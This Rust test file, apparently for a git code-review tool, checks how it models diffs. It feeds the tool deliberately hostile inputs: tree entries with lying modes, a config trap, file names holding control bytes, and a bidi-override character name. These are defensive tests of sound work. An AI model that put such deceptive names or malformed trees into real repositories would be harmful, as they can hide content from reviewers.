    let at = |path: &str| &m.files[file_index(&m, path)];
    assert_eq!(
        (
            at("fake_blob").status.as_str(),
            at("fake_blob").new_mode.as_deref()
        ),
        ("added", Some("100644"))
    );
    assert_eq!(at("fake_dir").new_mode.as_deref(), Some("40000"));
    assert_eq!(at("moved").status, "modified");
    assert_eq!(
        (
            at("moved").old_mode.as_deref(),
            at("moved").new_mode.as_deref()
        ),
        (Some("40000"), Some("40000"))
    );
    // The reason is in the JSON under its own name.
    let json: serde_json::Value = serde_json::from_str(&m.to_json()).unwrap();
    let reasons: Vec<&str> = json["not_analyzed"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n["reason"].as_str().unwrap())
        .collect();
    assert_eq!(reasons, ["bad_object"; 3]);
}

/// F1 of the review of R34: a directory entry whose mode has the directory
/// type bits but is not exactly 040000 (040755) and names a blob is a lie like
/// any other. The tree walk enters it (it goes by the type bits), so the
/// engine must list it, never drop it: it was in no file of the model, and
/// `check` agreed, which breaks I1 and P4.
#[test]
fn a_directory_entry_with_permission_bits_that_names_a_blob_is_listed() {
    let s = hostile_dir_modes();
    let m = build(&s);
    let paths: Vec<&str> = m
        .files
        .iter()
        .map(|f| f.new_path.as_deref().or(f.old_path.as_deref()).unwrap())
        .collect();
    assert_eq!(paths, ["odd_add", "odd_del", "odd_mod", "x.txt"]);
    for path in ["odd_add", "odd_del", "odd_mod"] {
        assert_one_zero_hunk(&m, path);
        assert_eq!(reasons_of(&m, path), [Reason::BadObject], "{path}");
    }
    assert_line_hunks(&m, "x.txt");
    let at = |path: &str| &m.files[file_index(&m, path)];
    assert_eq!(
        (
            at("odd_add").status.as_str(),
            at("odd_add").new_mode.as_deref()
        ),
        ("added", Some("40755"))
    );
    assert_eq!(
        (
            at("odd_del").status.as_str(),
            at("odd_del").old_mode.as_deref()
        ),
        ("deleted", Some("40755"))
    );
    assert_eq!(
        (
            at("odd_mod").old_mode.as_deref(),
            at("odd_mod").new_mode.as_deref()
        ),
        (Some("40755"), Some("40755"))
    );
    assert_eq!(m.not_analyzed.len(), 3, "{:#?}", m.not_analyzed);
}

/// R34: a file and a lying directory-mode entry at the same path, one on each
/// side, are one unit at that path (a type change), not two. A path belongs to
/// one file unit. The file that went away is not matched with `moved_a.txt`
/// (a rename search would pair them): the unit at `swap_a` has both sides.
#[test]
fn a_lying_entry_at_the_path_of_a_file_is_one_type_change() {
    let s = hostile_tree_swap();
    let m = build(&s);
    let paths: Vec<&str> = m
        .files
        .iter()
        .map(|f| f.new_path.as_deref().or(f.old_path.as_deref()).unwrap())
        .collect();
    assert_eq!(paths, ["moved_a.txt", "swap_a", "swap_b"]);
    let at = |path: &str| &m.files[file_index(&m, path)];
    let modes = |path: &str| (at(path).old_mode.clone(), at(path).new_mode.clone());
    assert_eq!(at("moved_a.txt").status, "added");
    assert_line_hunks(&m, "moved_a.txt");
    assert!(reasons_of(&m, "moved_a.txt").is_empty());
    for path in ["swap_a", "swap_b"] {
        assert_eq!(at(path).status, "type_change", "{path}");
        assert_one_zero_hunk(&m, path);
        assert_eq!(reasons_of(&m, path), [Reason::BadObject], "{path}");
    }
    assert_eq!(
        modes("swap_a"),
        (Some("100644".into()), Some("40000".into()))
    );
    assert_eq!(
        modes("swap_b"),
        (Some("40000".into()), Some("100644".into()))
    );
}

/// The same model whichever way it is built (I5), and with a small cap, a
/// lying entry is still `bad_object`: the object kind is looked at before its
/// size, and a tree or a blob that would be over the cap is not "too large".
#[test]
fn a_lying_entry_is_bad_object_under_any_cap() {
    let s = hostile_tree_diff();
    let opts = Options {
        max_blob_bytes: 1,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    for path in ["fake_blob", "fake_dir", "moved"] {
        assert_eq!(reasons_of(&m, path), [Reason::BadObject], "{path}");
    }
    assert_eq!(build(&s), build(&s));
}

/// R34: a lying entry in the diff degrades one file, but a lying entry on the
/// config path of the rules commit stays an error. Built-in rules in its place
/// would change governance without a word (I4).
#[test]
fn a_lying_entry_on_the_config_path_is_an_error_not_builtin_rules() {
    let s = hostile_config_entry();
    let result = build_model(s.repo.path(), &s.base, &s.head, None, &Options::default());
    match result {
        Err(Error::Git(message)) => {
            assert!(message.contains("a tree, not a blob"), "{message}");
        }
        other => panic!("expected Error::Git, got {other:?}"),
    }
}

/// F2 of the review of R34: the directory that holds the config file lies
/// (`.review-tool` is a directory mode that names a blob). That is the same
/// hazard as a lying `config.toml`: built-in rules in place of a config that
/// cannot be read would change governance without a word (I4). It is an error.
#[test]
fn a_lying_config_directory_is_an_error_not_builtin_rules() {
    let s = hostile_config_parent();
    let result = build_model(s.repo.path(), &s.base, &s.head, None, &Options::default());
    match result {
        Err(Error::Git(message)) => {
            assert!(message.contains("a blob, not a tree"), "{message}");
        }
        other => panic!("expected Error::Git, got {other:?}"),
    }
}

/// A config directory that is honestly absent is not an error: the model is
/// built on the built-in rules, and says so.
#[test]
fn an_absent_config_directory_gives_the_builtin_rules() {
    let s = rename_pure();
    let m = build(&s);
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.oid, None);
    assert_eq!(m.config.reason, None);
}

/// A config path that goes through a symlink or a gitlink means "no config":
/// nothing is followed and nothing is looked up, and the model still builds.
#[test]
fn config_through_symlinked_parent_is_builtin() {
    for s in [config_symlinked_parent(), config_gitlink_parent()] {
        let m = build(&s);
        assert_eq!(m.config.source, "builtin");
        assert_eq!(m.config.oid, None);
        assert!(m.not_analyzed.is_empty(), "{:#?}", m.not_analyzed);
        assert_line_hunks(&m, "code.txt");
    }
}

/// A tree with a directory mode that names a blob and a file mode that names a
/// tree, away from the config path, gives the built-in config and no panic. (On
/// the config path it is an error: `a_lying_config_directory_is_an_error_not_builtin_rules`.)
#[test]
fn a_hostile_tree_gives_a_builtin_config() {
    let m = build(&hostile_tree());
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.oid, None);
    assert!(m.files.is_empty());
}

#[test]
fn a_config_that_is_not_a_file_is_builtin() {
    let mut repo = RepoBuilder::new();
    repo.write("real.toml", b"x = 1\n");
    repo.symlink(CONFIG_PATH, "../real.toml");
    repo.write("code.txt", b"one\n");
    let base = repo.commit("base");
    repo.write("code.txt", b"one\ntwo\n");
    let head = repo.commit("edit");
    let m = build(&Scenario { repo, base, head });
    assert_eq!(m.config.source, "builtin");
    assert_eq!(m.config.oid, None);
}

// ---- diff range ----

#[test]
fn diff_range_starts_at_merge_base() {
    let mut s = diverged();
    let fork = rev_parse(&mut s.repo, "fork");
    let m = build(&s);
    assert_eq!(m.revisions.merge_base, fork);
    assert_eq!(m.revisions.base, s.base);
    assert_eq!(m.revisions.head, s.head);
    // `main.txt` is on the base branch only: it is not part of the change. A
    // diff from `base` itself would list it as deleted.
    let paths: Vec<&str> = m
        .files
        .iter()
        .map(|f| f.new_path.as_deref().or(f.old_path.as_deref()).unwrap())
        .collect();
    assert_eq!(paths, ["feature.txt"]);
}

#[test]
fn base_that_is_an_ancestor_is_its_own_merge_base() {
    let m = build(&rename_pure());
    assert_eq!(m.revisions.merge_base, m.revisions.base);
}

#[test]
fn unrelated_histories_are_a_usage_error() {
    let s = unrelated();
    let r = build_model(s.repo.path(), &s.base, &s.head, None, &Options::default());
    match r {
        Err(Error::Usage(m)) => assert!(m.contains("merge base"), "{m}"),
        other => panic!("expected a usage error, got {other:?}"),
    }
}

#[test]
fn base_equals_head_is_empty() {
    let s = rename_pure();
    let m = build_model(s.repo.path(), &s.head, &s.head, None, &Options::default()).unwrap();
    assert!(m.files.is_empty());
    assert!(m.hunks.is_empty());
    assert!(m.not_analyzed.is_empty());
    assert_eq!(m.revisions.base, m.revisions.head);
    assert_eq!(m.revisions.merge_base, m.revisions.head);
}

#[test]
fn invalid_options_are_a_usage_error_before_anything_opens() {
    // The path does not exist: a Git error would mean the options were not checked first.
    for opts in [
        Options {
            rename_limit: 0,
            ..Options::default()
        },
        Options {
            rename_percentage: f32::NAN,
            ..Options::default()
        },
        Options {
            rename_percentage: 1.5,
            ..Options::default()
        },
        Options {
            rename_percentage: -0.1,
            ..Options::default()
        },
    ] {
        let r = build_model(Path::new("/nonexistent/repo"), "a", "b", None, &opts);
        assert!(matches!(r, Err(Error::Usage(_))), "{opts:?}: {r:?}");
    }
}

// ---- kinds, ids, fingerprints ----

#[test]
fn every_hunk_has_kinds_and_ids() {
    use review_core::{ChangeKind, ContentKind};
    for (name, m) in models() {
        for h in &m.hunks {
            // The kinds follow the paths (`classification.rs` owns the rules):
            // these fixtures hold plain text, prose and code names, and the
            // only change kind other than an edit is a pure rename (no lines).
            let file = &m.files[h.file];
            let path = file.new_path.as_deref().or(file.old_path.as_deref());
            let path = path.expect("a path");
            let want = if path.starts_with(".review-tool/")
                || path.starts_with("docs/adr/")
                || path == "AGENTS.md"
            {
                ContentKind::Governance
            } else if path.ends_with("Cargo.lock")
                || path.ends_with("package-lock.json")
                || path.ends_with("yarn.lock")
            {
                ContentKind::Lockfile
            } else if *name == "lockfile_and_generated" && path.starts_with("gen/") {
                // The only scenario whose config has a `generated` glob.
                ContentKind::Generated
            } else if path.ends_with(".txt") || path.ends_with(".md") {
                ContentKind::Prose
            } else if path.ends_with(".json") {
                // `parse_reasons` has one config file (R46).
                ContentKind::Config
            } else if path.starts_with("tests/") {
                // The `test_links` fixture changes `tests/b.rs` (M1.5c).
                ContentKind::Test
            } else {
                ContentKind::Code
            };
            assert_eq!(h.content_kind, want, "{name}: {path}");
            let pure_rename = file.status == "renamed" && file.old_oid == file.new_oid;
            if h.change_kind == ChangeKind::Renamed {
                assert!(pure_rename, "{name}: {path}");
            }
            assert!(is_hex64(&h.id) && is_hex64(&h.fingerprint), "{name}: {h:?}");
        }
        assert_eq!(m.schema_version, 2);
    }
}

#[test]
fn hunk_ids_are_unique_in_the_model() {
    for (name, m) in models() {
        let mut ids: Vec<&str> = m.hunks.iter().map(|h| h.id.as_str()).collect();
        ids.sort_unstable();
        let before = ids.len();
        ids.dedup();
        assert_eq!(ids.len(), before, "{name}: a hunk id repeats");
    }
    // Two hunks with one fingerprint still get two ids.
    let m = build(&identical());
    let hunks = hunks_of(&m, "rep.txt");
    assert_eq!(hunks.len(), 2);
    assert_eq!(
        hunks[0].fingerprint, hunks[1].fingerprint,
        "same edit and context"
    );
    assert_ne!(hunks[0].id, hunks[1].id);
}

/// A mode change on an edited file changes the fingerprint of every line hunk
/// (R22), and two different binary contents change the zero-line fingerprint
/// (R5): the file identity reaches the model.
#[test]
fn file_identity_is_used() {
    // Same content edit, with and without the chmod.
    let with_mode = build(&mode_and_edit());
    let mut repo = RepoBuilder::new();
    repo.write("modeedit.sh", b"#!/bin/sh\necho hi\n");
    let base = repo.commit("base");
    repo.write("modeedit.sh", b"#!/bin/sh\necho hi\necho more\n");
    let head = repo.commit("edit");
    let without_mode = build(&Scenario { repo, base, head });
    let (a, b) = (
        hunks_of(&with_mode, "modeedit.sh"),
        hunks_of(&without_mode, "modeedit.sh"),
    );
    assert!(!a.is_empty());
    assert_eq!(a.len(), b.len());
    for (x, y) in a.iter().zip(&b) {
        assert_eq!(
            (x.old_start, x.old_len, x.new_start, x.new_len),
            (y.old_start, y.old_len, y.new_start, y.new_len)
        );
        assert_ne!(x.fingerprint, y.fingerprint);
        assert_ne!(x.id, y.id);
    }

    // The same binary path and modes, other content.
    let one = build(&binary_modified());
    let mut repo = RepoBuilder::new();
    repo.write("blob.bin", b"\x00\x01\x02\x03binary\x00");
    let base = repo.commit("base");
    repo.write("blob.bin", b"\x00\x01\x02\x05other\x00");
    let head = repo.commit("edit binary differently");
    let two = build(&Scenario { repo, base, head });
    let (x, y) = (hunks_of(&one, "blob.bin"), hunks_of(&two, "blob.bin"));
    assert_ne!(x[0].fingerprint, y[0].fingerprint);
    assert_ne!(x[0].id, y[0].id);
}

// ---- determinism (I5) and odd names (I3) ----

#[test]
fn two_builds_are_equal() {
    for (name, s) in scenarios().iter().filter(|(n, _)| *n != "unrelated") {
        let (a, b) = (build(s), build(s));
        assert_eq!(a, b, "{name}");
        assert_eq!(a.to_json(), b.to_json(), "{name}");
    }
}

#[test]
fn building_a_model_runs_nothing_in_the_trap() {
    let (_, s) = scenarios()
        .iter()
        .find(|(n, _)| *n == "config_trap")
        .expect("config_trap is registered");
    let m = build(s);
    assert!(!m.files.is_empty());
    assert!(!s.repo.path().join(TRAP_SENTINEL).exists());
}

#[test]
fn json_is_valid_for_odd_paths() {
    let s = odd_paths();
    let m = build(&s);
    let json = m.to_json();
    // Nothing raw: no ESC and no control byte except the newlines of the layout.
    assert!(json.bytes().all(|b| b == b'\n' || (b >= b' ' && b != 0x7f)));
    let value: serde_json::Value = serde_json::from_str(&json).expect("valid JSON");
    let files = value["files"].as_array().expect("files");
    assert_eq!(files.len(), 3);

    let mut raw_paths = std::collections::BTreeSet::new();
    for f in files {
        let hex = f["new_path_bytes_hex"]
            .as_str()
            .expect("hex of the new path");
        let raw = unhex(hex);
        // The text form is the escaped form of the same bytes, and round-trips.
        assert_eq!(f["new_path"].as_str(), Some(escape_text(&raw).as_str()));
        assert_eq!(f["old_path_bytes_hex"].as_str(), Some(hex));
        raw_paths.insert(raw);
    }
    // The names are the ones git reports (R16).
    assert_eq!(
        raw_paths,
        git_changed_paths(s.repo.path(), &s.base, &s.head)
    );
    // The three awkward names are all there.
    assert!(raw_paths.contains(&b"a\nb"[..]));
    assert!(raw_paths.contains(&b"esc\x1bn"[..]));
    assert!(raw_paths.contains(&b"bad\xffn"[..]));
    // And the model has line hunks for each.
    for f in 0..3 {
        assert!(m.hunks.iter().any(|h| h.file == f && !is_zero(h)));
    }
}

#[test]
fn unicode_bidi_content_is_modelled_unchanged() {
    let with = build(&bidi());
    let without = build(&bidi_variant(false));
    let escaped = escape_text(BIDI_PATH.as_bytes());
    assert_line_hunks(&with, &escaped);
    assert_line_hunks(&without, &escaped);
    let (a, b) = (hunks_of(&with, &escaped), hunks_of(&without, &escaped));
    assert_eq!(a.len(), 1);
    assert_eq!(b.len(), 1);
    // The hidden character is part of the edit, so the identity differs.
    assert_ne!(a[0].fingerprint, b[0].fingerprint);
    assert_ne!(a[0].id, b[0].id);
    // The JSON carries no raw override or other invisible character.
    let json = with.to_json();
    assert!(!json.contains('\u{202e}'), "{json}");
    assert!(json.contains("bidi\\\\u{202e}name.txt"), "{json}");
}

// ---- #17: a `not_analyzed` entry names its file by index and path bytes ----

/// Every entry joins to its file by index, and its path text and bytes are the
/// ones the file shows: the new path, else the old one.
fn assert_entries_name_their_files(name: &str, m: &Model) {
    for n in &m.not_analyzed {
        let f = m
            .files
            .get(n.file)
            .unwrap_or_else(|| panic!("{name}: file {} is out of range: {n:?}", n.file));
        let (text, hex) = match (&f.new_path, &f.old_path) {
            (Some(_), _) => (&f.new_path, &f.new_path_bytes_hex),
            _ => (&f.old_path, &f.old_path_bytes_hex),
        };
        assert_eq!(Some(&n.path), text.as_ref(), "{name}: {n:?}");
        assert_eq!(Some(&n.path_bytes_hex), hex.as_ref(), "{name}: {n:?}");
        assert_eq!(
            escape_text(&unhex(&n.path_bytes_hex)),
            n.path,
            "{name}: the hex is the bytes of the path"
        );
    }
}

#[test]
fn every_not_analyzed_entry_names_its_file() {
    let mut seen = 0;
    for (name, m) in models() {
        assert_entries_name_their_files(name, m);
        seen += m.not_analyzed.len();
    }
    assert!(seen > 0, "no scenario lists a file");
}

/// A renamed file is named by its new path, and the entry says which file it
/// is, so two names that escape alike would still not be mixed up.
#[test]
fn a_renamed_files_entry_uses_the_new_path_and_its_index() {
    let m = build(&eq_classes());
    let n = m
        .not_analyzed
        .iter()
        .find(|n| n.path == "bin_new.dat")
        .expect("the renamed binary is listed");
    let f = &m.files[n.file];
    assert_eq!(f.status, "renamed");
    assert_eq!(f.old_path.as_deref(), Some("bin_old.dat"));
    assert_eq!(unhex(&n.path_bytes_hex), b"bin_new.dat");
}

/// A path that is not UTF-8, and one with control characters, differ from
/// their escaped text: the hex is the exact bytes.
#[test]
fn a_not_analyzed_path_that_is_not_text_keeps_its_exact_bytes() {
    let s = odd_paths();
    let opts = Options {
        max_blob_bytes: 5,
        ..Options::default()
    };
    let m = build_with(&s, &opts);
    assert_eq!(m.not_analyzed.len(), 3, "{:#?}", m.not_analyzed);
    assert_entries_name_their_files("odd_paths", &m);
    let hexes: Vec<Vec<u8>> = m
        .not_analyzed
        .iter()
        .map(|n| unhex(&n.path_bytes_hex))
        .collect();
    assert!(hexes.contains(&b"bad\xffn".to_vec()), "{hexes:?}");
    assert!(hexes.contains(&b"a\nb".to_vec()), "{hexes:?}");
    // The entries are sorted by path bytes, then reason.
    assert!(hexes.windows(2).all(|w| w[0] <= w[1]), "{hexes:?}");
}

/// The fields serialize in the order the struct declares them: `file`, `path`,
/// `path_bytes_hex`, `reason`.
#[test]
fn not_analyzed_serializes_in_a_fixed_field_order() {
    let json = build(&eq_classes()).to_json();
    let at = json.find("\"not_analyzed\"").expect("not_analyzed");
    let entry = &json[at..];
    let pos = |key: &str| entry.find(key).unwrap_or_else(|| panic!("no {key}"));
    assert!(
        pos("\"file\"") < pos("\"path\"")
            && pos("\"path\"") < pos("\"path_bytes_hex\"")
            && pos("\"path_bytes_hex\"") < pos("\"reason\""),
        "{entry}"
    );
}
